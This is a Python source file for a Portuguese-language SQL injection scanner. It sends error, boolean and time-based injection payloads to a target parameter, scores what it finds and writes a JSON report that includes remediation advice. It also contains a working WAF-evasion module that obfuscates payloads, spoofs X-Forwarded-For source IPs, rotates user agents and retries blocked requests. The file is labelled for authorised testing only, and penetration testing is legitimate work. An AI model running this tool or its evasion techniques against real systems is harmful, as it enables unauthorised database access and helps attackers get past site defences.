#!/usr/bin/env python3
"""
sqli-kali.py - Scanner de SQL Injection com modulo anti-WAF/firewall.
Uso: apenas em alvos com autorizacao formal para teste.

Exemplos:
  python3 sqli-kali.py -u "https://site.com/produto?id=1"
  python3 sqli-kali.py -u "https://site.com/produto?id=1" -p "nome=teste" --bypass --tamper comentarios,case,espacos
  python3 sqli-kali.py -u "https://site.com/login" -m POST --proxy http://127.0.0.1:8080
"""
import argparse
import json
import random
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

UA = [
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0 Safari/537.36",
]

ERROR_SIGS = [
    (r"you have an error in your sql syntax|mysql_fetch|mysqli?_num_rows|mariadb", "MySQL/MariaDB"),
    (r"postgresql|pg_query|pg_sleep|unterminated quoted", "PostgreSQL"),
    (r"ORA-\d{5}|quoted string not properly terminated", "Oracle"),
    (r"microsoft ole db provider for sql server|unclosed quotation mark|sqlexception", "SQL Server"),
    (r"sqlite\/jdbcdriver|sqlite3\.operationalerror", "SQLite"),
    (r"db2 sql error|sqlcode=-?\d+", "DB2"),
]

WAF_SIGS = [
    (r"cloudflare|cf-ray", "Cloudflare"),
    (r"akamai|akamaighost", "Akamai"),
    (r"sucuri|cloudserver|x-sucuri", "Sucuri"),
    (r"incapsula|incap_ses|x-iinfo", "Imperva/Incapsula"),
    (r"mod_security|modsecurity|libwww-perl", "ModSecurity"),
    (r"wordfence", "Wordfence (WPS)"),
    (r"wordpress|wp-content|wp-login|wordpress_logged_in", "WordPress"),
    (r"f5bigip|bigip", "F5 BIG-IP"),
    (r"fortiweb|barracuda", "FortiWeb/Barracuda"),
    (r"netscaler|citrix", "NetScaler"),
    (r"awswaf|aws-waf", "AWS WAF"),
    (r"wallarm", "Wallarm"),
]

BLOCK_RE = re.compile(
    r"blocked|forbidden|access denied|request blocked|security check|bot detection|captcha|"
    r"cf-error|not acceptable|denied by|policy violation|rate limit",
    re.I,
)
BLOCK_STATUS = (401, 403, 406, 407, 429, 503)


def log(msg):
    print(msg, flush=True)


def rand_ip():
    return "%d.%d.%d.%d" % (
        random.randint(10, 200),
        random.randint(0, 255),
        random.randint(0, 255),
        random.randint(1, 254),
    )


def build_headers(args, attempt=0):
    h = {
        "User-Agent": random.choice(UA),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7",
        "Connection": "close",
    }
    if attempt % 2 == 1:
        h["X-Requested-With"] = "XMLHttpRequest"
        h["Accept"] = "application/json,text/plain,*/*"
    if args.bypass and args.forwarded:
        ip = rand_ip()
        h["X-Forwarded-For"] = ip
        h["X-Real-IP"] = ip
        h["X-Originating-IP"] = ip
        h["X-Forwarded-Host"] = "localhost"
        h["X-Forwarded-Proto"] = "http"
    if args.cookie:
        h["Cookie"] = args.cookie
    return h


def tamper(payload, modes):
    out = payload
    if "comentarios" in modes:
        out = re.sub(
            r"\b(AND|OR|UNION|SELECT|SLEEP|WAITFOR|ORDER)\b",
            lambda m: "/*%s*/%s" % (random.randint(1000, 9999), m.group(0)),
            out,
            flags=re.I,
        )
    if "case" in modes:
        out = re.sub(
            r"\b(AND|OR|UNION|SELECT|SLEEP|WAITFOR|FROM|WHERE)\b",
            lambda m: m.group(0).upper() if random.random() > 0.5 else m.group(0).lower(),
            out,
        )
    if "espacos" in modes:
        out = re.sub(r" ", lambda m: " " * random.randint(1, 4), out)
    if "unicode" in modes:
        out = out.replace("'", "%u0027").replace('"', "%u0022")
    if "concatenacao" in modes:
        out = re.sub(r"\bAND\b", "||'a'='a' AND ", out, flags=re.I)
        out = re.sub(r"\bOR\b", "||'a'='a' OR ", out, flags=re.I)
    if "urlencode" in modes:
        out = urllib.parse.quote(out, safe="")
    return out


def detect_dbms(body):
    for pat, name in ERROR_SIGS:
        if re.search(pat, body, re.I):
            return name
    return None


def detect_waf(headers, body):
    blob = "\n".join("%s: %s" % kv for kv in headers.items()) + "\n" + body[:4000]
    found = []
    for pat, name in WAF_SIGS:
        if re.search(pat, blob, re.I) and name not in found:
            found.append(name)
    return found


def request(url, method, body, args, attempt=0):
    headers = build_headers(args, attempt)
    data = body.encode() if body else None
    if data:
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    opener = urllib.request.build_opener()
    if args.proxy:
        opener.add_handler(urllib.request.ProxyHandler({"http": args.proxy, "https": args.proxy}))
    opener.add_handler(urllib.request.HTTPRedirectHandler())
    start = time.time()
    try:
        with opener.open(req, timeout=args.timeout) as res:
            raw = res.read()
            text = raw.decode("utf-8", "replace")
            hdrs = {k: v for k, v in res.headers.items()}
            return {
                "status": res.status,
                "body": text,
                "length": len(text),
                "time": int((time.time() - start) * 1000),
                "headers": hdrs,
                "error": None,
            }
    except urllib.error.HTTPError as e:
        raw = e.read()
        text = raw.decode("utf-8", "replace")
        hdrs = {k: v for k, v in e.headers.items()} if e.headers else {}
        return {
            "status": e.code,
            "body": text,
            "length": len(text),
            "time": int((time.time() - start) * 1000),
            "headers": hdrs,
            "error": None,
        }
    except Exception as e:  # noqa: BLE001
        return {
            "status": 0,
            "body": "",
            "length": 0,
            "time": int((time.time() - start) * 1000),
            "headers": {},
            "error": str(e),
        }


SCORE_BASE = {
    "erro": 9.3,
    "union": 9.8,
    "booleano": 7.5,
    "tempo": 6.8,
    "aspas": 5.5,
}

IMPACT = {
    "erro": "O banco de dados devolve mensagens de erro ao cliente, expondo o schema e permitindo enumeracao de tabelas e colunas.",
    "union": "O UNION SELECT injeta colunas controladas na resposta, confirmando leitura direta de qualquer tabela do banco.",
    "booleano": "A condicao booleana altera a resposta da consulta, permitindo extracao de dados bit a bit sem erro visivel.",
    "tempo": "A funcao de espera permite responder a comandos SQL pelo tempo de resposta, abrindo caminho para extracao e comandos mais invasivos.",
    "aspas": "Aspas quebram a consulta, sendo a base para outros ataques de injecao.",
}

REMEDIATION = {
    "erro": "Use consultas parametrizadas, desative a exibicao de erros em producao e aplique usuario de banco com privilegios minimos.",
    "union": "Adote prepared statements, valide tipos no servidor e restrinja o usuario do banco.",
    "booleano": "Substitua concatenacao de strings por prepared statements e valide tipos no backend.",
    "tempo": "Parametrize as consultas, limite o tempo de execucao e restrinja funcoes de espera.",
    "aspas": "Escape os dados ou use prepared statements para todo valor vindo do usuario.",
}


def severity_for(score):
    if score >= 9:
        return "critica"
    if score >= 7:
        return "alta"
    if score >= 4:
        return "media"
    return "baixa"


def score_finding(kind, confidence):
    base = SCORE_BASE.get(kind, 5.0)
    penalty = 1 - min(1.0, max(0.0, confidence)) / 100.0
    return round(min(10.0, base * (1 - penalty * 0.35)), 1)


def is_blocked(res):
    if not res["status"]:
        return False
    if res["status"] in BLOCK_STATUS:
        return True
    return bool(BLOCK_RE.search(res["body"][:2000]))


def send(url, method, body, args, value_label):
    """Envia com intervalo, deteccao de bloqueio e bypass."""
    if args.delay > 0:
        time.sleep(random.uniform(args.delay, args.delay + args.jitter))
    res = request(url, method, body, args, 0)
    attempt = 0
    while is_blocked(res) and args.bypass and attempt < args.max_retries:
        waf = detect_waf(res["headers"], res["body"])
        log(
            "  [bypass] bloqueado (HTTP %s%s) -> variante %d/%d"
            % (res["status"], (" " + ", ".join(waf)) if waf else "", attempt + 2, args.max_retries + 1)
        )
        attempt += 1
        time.sleep(random.uniform(args.delay, args.delay + args.jitter))
        res = request(url, method, body, args, attempt)
    return res, attempt


def build_url(base, name, value):
    parts = urllib.parse.urlsplit(base)
    q = urllib.parse.parse_qsl(parts.query, keep_blank_values=True)
    q = [(k, value if k == name else v) for k, v in q] or [(name, value)]
    return urllib.parse.urlunsplit(
        (parts.scheme, parts.netloc, parts.path, urllib.parse.urlencode(q), parts.fragment)
    )


def build_body(template, name, value):
    q = urllib.parse.parse_qsl(template, keep_blank_values=True)
    q = [(k, value if k == name else v) for k, v in q] or [(name, value)]
    return urllib.parse.urlencode(q)


def similar(a, b):
    if not a["length"] and not b["length"]:
        return 1.0
    ratio = min(a["length"], b["length"]) / max(a["length"], b["length"], 1)
    sa = set(a["body"][:4000].split())
    sb = set(b["body"][:4000].split())
    inter = len(sa & sb)
    jac = inter / len(sa | sb) if (sa | sb) else 1.0
    return ratio * 0.5 + jac * 0.5


def payloads_for(value, kind, suffix):
    numeric = bool(re.match(r"^-?\d+(\.\d+)?$", value.strip()))
    if kind == "aspas":
        return ["'%s" % suffix, '"%s' % suffix]
    if kind == "erro":
        return ["'%s" % suffix, "') %s" % suffix] if not numeric else ["%s'%s" % (value, suffix)]
    if kind == "booleano":
        if numeric:
            return ["%s AND 1=1%s" % (value, suffix), "%s AND 1=2%s" % (value, suffix)]
        return ["' AND 1=1%s" % suffix, "' AND 1=2%s" % suffix]
    if kind == "tempo":
        if numeric:
            return [
                "%s; SELECT SLEEP(5)%s" % (value, suffix),
                "%s; SELECT pg_sleep(5)%s" % (value, suffix),
                "%s; WAITFOR DELAY '0:0:5'%s" % (value, suffix),
            ]
        return [
            "' AND SLEEP(5)%s" % suffix,
            "'; SELECT pg_sleep(5);%s" % suffix,
            "'; WAITFOR DELAY '0:0:5';%s" % suffix,
        ]
    return []


def test_param(base, name, value, args, method="GET", template=None):
    findings = []
    waf_seen = []
    blocked = 0
    reqs = 0
    suffix = "/*%d*/" % random.randint(10000, 99999)
    modes = [m.strip() for m in args.tamper.split(",") if m.strip()]

    def do(val, tmpl_value=None):
        nonlocal reqs
        reqs += 1
        if method == "GET":
            return send(build_url(base, name, val), "GET", None, args, val)
        return send(base, "POST", build_body(template or "", name, val), args, val)

    log("[%s] baseline..." % name)
    base_res, _ = do(value)
    if base_res["status"] == 0:
        log("  erro: %s" % base_res["error"])
        return findings, waf_seen, blocked, reqs
    log("  HTTP %s | %s bytes | %sms" % (base_res["status"], base_res["length"], base_res["time"]))
    for w in detect_waf(base_res["headers"], base_res["body"]):
        if w not in waf_seen:
            waf_seen.append(w)

    for kind in args.tests:
        for payload in payloads_for(value, kind, suffix):
            variant = tamper(payload, modes) if (args.bypass and modes) else payload
            res, tries = do(variant)
            blocked += tries
            log(
                "  %s: %s -> %s/%sb/%sms"
                % (kind, variant[:48], res["status"], res["length"], res["time"])
            )
            for w in detect_waf(res["headers"], res["body"]):
                if w not in waf_seen:
                    waf_seen.append(w)
            dbms = detect_dbms(res["body"])
            if kind in ("aspas", "erro") and dbms:
                findings.append(
                    {
                        "parameter": name,
                        "type": "erro",
                        "dbms": dbms,
                        "payload": variant,
                        "evidence": "Mensagem de erro de banco (%s)" % dbms,
                        "confidence": 95,
                    }
                )
                break
            if kind == "booleano":
                f_payload = payloads_for(value, kind, suffix)[1]
                f_variant = tamper(f_payload, modes) if (args.bypass and modes) else f_payload
                fres, ftries = do(f_variant)
                blocked += ftries
                st = similar(base_res, res)
                sf = similar(base_res, fres)
                if st > 0.85 and sf < 0.7:
                    findings.append(
                        {
                            "parameter": name,
                            "type": "booleano",
                            "payload": "%s | %s" % (variant, f_variant),
                            "evidence": "TRUE identica (%.0f%%), FALSE diverge (%.0f%%)"
                            % (st * 100, sf * 100),
                            "confidence": int(min(95, 55 + (st - sf) * 60)),
                        }
                    )
                    break
            if kind == "tempo" and res["time"] > base_res["time"] + 4000 and res["time"] > 3000:
                findings.append(
                    {
                        "parameter": name,
                        "type": "tempo",
                        "payload": variant,
                        "evidence": "Demora %sms (baseline %sms)" % (res["time"], base_res["time"]),
                        "confidence": 85,
                    }
                )
                break
    for f in findings:
        f["score"] = score_finding(f["type"], f.get("confidence", 0))
        f["severity"] = severity_for(f["score"])
        f["impact"] = IMPACT.get(f["type"], "")
        f["remediation"] = REMEDIATION.get(f["type"], "")
    return findings, waf_seen, blocked, reqs


def main():
    ap = argparse.ArgumentParser(description="Scanner de SQL Injection com bypass de WAF/firewall")
    ap.add_argument("-u", "--url", required=True, help="URL alvo")
    ap.add_argument("-p", "--params", default="", help="Parametros extras: nome=valor,nome2=valor2")
    ap.add_argument("-m", "--method", default="GET", choices=["GET", "POST"])
    ap.add_argument("-t", "--timeout", type=float, default=10)
    ap.add_argument("--delay", type=float, default=0.25, help="Intervalo entre requisicoes (s)")
    ap.add_argument("--jitter", type=float, default=0.4, help="Aleatoriedade adicional (s)")
    ap.add_argument("--proxy", default="", help="Proxy HTTP (ex.: http://127.0.0.1:8080)")
    ap.add_argument("--cookie", default="", help="Cookie header para manter sessao")
    ap.add_argument("--bypass", action="store_true", help="Ativa evasão de WAF/firewall")
    ap.add_argument("--forwarded", action="store_true", help="Envia X-Forwarded-For e similares")
    ap.add_argument(
        "--tamper",
        default="comentarios,case",
        help="Tecnicas: comentarios,case,espacos,unicode,concatenacao,urlencode",
    )
    ap.add_argument("--max-retries", type=int, default=2)
    ap.add_argument("--tests", default="aspas,erro,booleano,tempo")
    ap.add_argument("--out", default="sqli-report.json")
    args = ap.parse_args()

    args.tests = [t.strip() for t in args.tests.split(",") if t.strip()]
    base = args.url if args.url.startswith(("http://", "https://")) else "https://" + args.url

    params = []
    parsed = urllib.parse.parse_qsl(urllib.parse.urlsplit(base).query, keep_blank_values=True)
    for k, v in parsed:
        params.append((k, v))
    for raw in [p for p in args.params.split(",") if p.strip()]:
        if "=" in raw:
            k, v = raw.split("=", 1)
            params.append((k.strip(), v))

    if not params:
        log("Nenhum parametro encontrado. Use -p nome=valor")
        return 1

    report = {
        "target": base,
        "startedAt": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "parameters": [{"name": k, "value": v} for k, v in params],
        "findings": [],
        "requests": 0,
        "blocked": 0,
        "waf": [],
    }

    log("Alvo: %s" % base)
    log("Parametros: %s" % ", ".join(k for k, _ in params))
    log("Bypass: %s | tamper: %s" % (args.bypass, args.tamper))
    log("-" * 60)

    for name, value in params:
        log("Testando parametro '%s'..." % name)
        f, waf, blocked, reqs = test_param(base, name, value, args, args.method)
        report["findings"].extend(f)
        report["requests"] += reqs
        report["blocked"] += blocked
        for w in waf:
            if w not in report["waf"]:
                report["waf"].append(w)
        for item in f:
            log("  >>> %s (%s) confianca %s%%" % (item["type"], item["parameter"], item["confidence"]))

    log("-" * 60)
    log("Achados: %d | requisicoes: %d | bloqueios contornados: %d" % (
        len(report["findings"]), report["requests"], report["blocked"]))
    if report["waf"]:
        log("WAF detectado: %s" % ", ".join(report["waf"]))

    counts = {"critica": 0, "alta": 0, "media": 0, "baixa": 0}
    for f in report["findings"]:
        counts[f["severity"]] += 1
    if report["findings"]:
        risk_score = round(
            min(10.0, max(f["score"] for f in report["findings"]) + 0.3 * (len(report["findings"]) - 1)), 1
        )
    else:
        risk_score = 0.0
    if risk_score >= 9:
        risk_level = "critico"
    elif risk_score >= 7:
        risk_level = "alto"
    elif risk_score >= 4:
        risk_level = "moderado"
    else:
        risk_level = "baixo"
    report["risk"] = {
        "score": risk_score,
        "level": risk_level,
        "counts": counts,
        "executive": "Alvo %s: %d injecao(oes) SQL confirmada(s). Nota de risco %.1f/10 (%s)."
        % (base, len(report["findings"]), risk_score, risk_level),
    }
    log("")
    log("=" * 60)
    log("GRAVIDADE: %.1f/10 (%s)" % (risk_score, risk_level.upper()))
    log("  critica: %d | alta: %d | media: %d | baixa: %d"
        % (counts["critica"], counts["alta"], counts["media"], counts["baixa"]))
    for f in sorted(report["findings"], key=lambda x: -x["score"]):
        log("  -> %s [%s] %.1f/10 - %s" % (f["parameter"], f["type"], f["score"], f["evidence"]))
    log("=" * 60)

    with open(args.out, "w") as fh:
        json.dump(report, fh, indent=2, ensure_ascii=False)
    log("Relatorio salvo em %s" % args.out)
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\nInterrompido.")
        sys.exit(130)
